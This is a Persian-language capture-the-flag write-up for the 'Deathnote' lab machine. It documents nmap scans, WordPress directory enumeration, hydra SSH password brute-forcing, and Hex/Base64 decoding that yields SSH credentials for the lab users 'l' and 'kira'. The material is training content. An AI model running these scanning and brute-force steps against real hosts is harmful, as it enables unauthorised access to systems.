# Deathnote — CTF Write-up

مستند مراحل انجام‌شده در آزمایشگاه VirtualBox | ۲۴ تا ۲۶ دسامبر ۲۰۲۶

## 1. مشخصات محیط

| مورد | مقدار |
|---|---|
| ماشین هدف | Deathnote |
| سیستم مهاجم | Kali Linux |
| شبکه | `192.168.56.0/24` |
| IP هدف | `192.168.56.112` |
| دامنه | `deathnote.vuln` |
| وضعیت نهایی ثبت‌شده | دسترسی SSH با کاربر `kira` |

## 2. Reconnaissance — شناسایی میزبان

```bash
nmap -sn -n 192.168.56.0/24
```

با استفاده از Host Discovery چهار میزبان فعال شناسایی شدند: `.100`، `.104`، `.112` و `.101`. ماشین `.112` به عنوان هدف بررسی شد.

## 3. Service Enumeration — شناسایی سرویس‌ها

```bash
nmap -sV -sC -sS -p 22,80 -n 192.168.56.112
```

| پورت | وضعیت | سرویس | نسخه |
|---|---|---|---|
| 22/TCP | Open | SSH | OpenSSH 7.9p1 Debian 10+deb10u2 |
| 80/TCP | Open | HTTP | Apache 2.4.38 (Debian) |

این اسکن صرفاً دو پورت مشخص‌شده را بررسی کرده است و اسکن کامل پورت‌ها محسوب نمی‌شود.

## 4. تنظیم نام دامنه و بررسی وب‌سایت

دامنه هدف در فایل `/etc/hosts` سیستم Kali تعریف شد. نگاشت متناظر:

```text
192.168.56.112 deathnote.vuln
```

سپس آدرس زیر بررسی شد:

```text
http://deathnote.vuln/wordpress
```

## 5. Web Enumeration — شناسایی مسیرهای WordPress

```bash
dirb http://deathnote.vuln/wordpress
```

ابزار DIRB نسخه 2.22 با wordlist پیش‌فرض `common.txt` اجرا شد.

| مسیر | نتیجه |
|---|---|
| `/wordpress/wp-admin/` | مسیر مدیریت |
| `/wordpress/wp-content/` | محتوای وردپرس |
| `/wordpress/wp-includes/` | Directory Listing فعال |
| `/wordpress/wp-content/uploads/` | Directory Listing فعال |
| `/wordpress/wp-content/upgrade/` | Directory Listing فعال |
| `/wordpress/xmlrpc.php` | HTTP 405 |
| `/wordpress/index.php` | HTTP 301 |

خروجی نهایی DIRB: تعداد 32284 درخواست دانلود ثبت‌شده و 11 مورد FOUND.

## 6. دسترسی به داشبورد WordPress

طبق یادداشت ثبت‌شده، مسیر `wp-admin` بررسی و ورود با اطلاعات زیر انجام شد:

| Username | Password |
|---|---|
| `kira` | `iamjustic3` |

نحوه کشف اولیه این اطلاعات و محتوای داشبورد در لاگ ارسالی ثبت نشده است.

## 7. SSH Password Testing — دسترسی اولیه

ابتدا کاربر `kira` با فایل `note.txt` آزمایش شد:

```bash
hydra -l kira -P note.txt ssh://192.168.56.112
```

نتیجه: هیچ رمز معتبری پیدا نشد.

سپس کاربر `l` بررسی شد:

```bash
hydra -l l -P note.txt ssh://192.168.56.112
```

خروجی موفق:

```text
[22][ssh] host: 192.168.56.112   login: l   password: death4me
```

برای هر کاربر 43 تلاش ورود ثبت شده است. Hydra در اجرای دوم هشدار و خطای اتصال نیز گزارش کرد، اما اعتبار اطلاعات ورود با اتصال SSH بعدی تأیید شد. منشأ فایل `note.txt` در مستند اولیه مشخص نشده است.

## 8. Initial Access — ورود با کاربر l

```bash
ssh l@192.168.56.112
id
ls
cat user.txt
```

```text
uid=1000(l) gid=1000(l)
Linux deathnote 4.19.0-17-amd64
```

فایل `user.txt` حاوی رشته‌ای با ساختار Brainfuck بود. رمزگشایی آن در مراحل ثبت‌شده انجام نشده است.

## 9. Local Enumeration — بررسی فایل‌های محلی

```bash
cd /opt
ls
cd L
ls
cd kira-case/
ls
cat case-file.txt
```

ساختار کشف‌شده:

```text
/opt/L/
├── kira-case/
│   └── case-file.txt
└── fake-notebook-rule/
    ├── case.wav
    └── hint
```

فایل `case-file.txt` به پوشه `fake-notebook-rule` اشاره می‌کرد. در ادامه:

```bash
cd ../fake-notebook-rule/
ls
cat case.wav
cat hint
```

محتوای `hint` برابر `use cyberchef` بود. محتوای `case.wav` برخلاف پسوند آن به صورت رشته Hex نمایش داده شد:

```text
63 47 46 7a 63 33 64 6b 49 44 6f 67 61 32 6c 79 59 57 6c 7a 5a 58 5a 70 62 43 41 3d
```

## 10. Decoding — رمزگشایی با CyberChef

Recipe ثبت‌شده:

1. From Hex
2. From Base64

خروجی میانی:

```text
cGFzc3dkIDoga2lyYWlzZXZpbCA=
```

خروجی نهایی:

```text
passwd : kiraisevil
```

رمز کاربر `kira` به دست آمد.

## 11. User Pivot — ورود با کاربر kira

```bash
ssh kira@192.168.56.112
ls
cat kira.txt
```

ورود موفق بود و فایل `kira.txt` مشاهده شد:

```text
cGxlYXNlIHByb3RlY3Qgb25lIG9mIHRoZSBmb2xsb3dpbmcgCjEuIEwgKC9vcHQpCjIuIE1pc2EgKC92YXIp
```

برای تکمیل خوانایی مستند، محتوای Base64 این فایل نیز هنگام تهیه گزارش رمزگشایی شد (این مرحله در لاگ اصلی ثبت نشده بود):

```text
please protect one of the following 
1. L (/opt)
2. Misa (/var)
```

## 12. Attack Path — خلاصه مسیر طی‌شده

```mermaid
flowchart TD
 A[Host Discovery] --> B[SSH and HTTP Enumeration]
 B --> C[WordPress Enumeration]
 C --> D[WordPress Dashboard]
 D --> E[SSH Password Testing]
 E --> F[SSH Access as l]
 F --> G[Local File Enumeration]
 G --> H[Hex and Base64 Decoding]
 H --> I[SSH Access as kira]
 I --> J[kira.txt]
```

## 13. جمع‌بندی

- شناسایی ماشین هدف و سرویس‌های SSH و HTTP: موفق.
- بررسی WordPress و ورود به داشبورد: طبق یادداشت موفق.
- دسترسی SSH با کاربر `l`: موفق.
- کشف و رمزگشایی اطلاعات ورود کاربر `kira`: موفق.
- دسترسی SSH با کاربر `kira`: موفق.
- Privilege Escalation به root و دریافت Root Flag: در لاگ ارسالی ثبت نشده است.

این Write-up صرفاً مراحل ثبت‌شده در آزمایشگاه را مستند می‌کند و ادعای تکمیل ماشین یا دستیابی به root ندارد. اطلاعات ورود آزمایشگاهی به منظور بازتولید مراحل حفظ شده‌اند؛ پیش از انتشار عمومی، مناسب بودن انتشار آن‌ها بررسی شود.
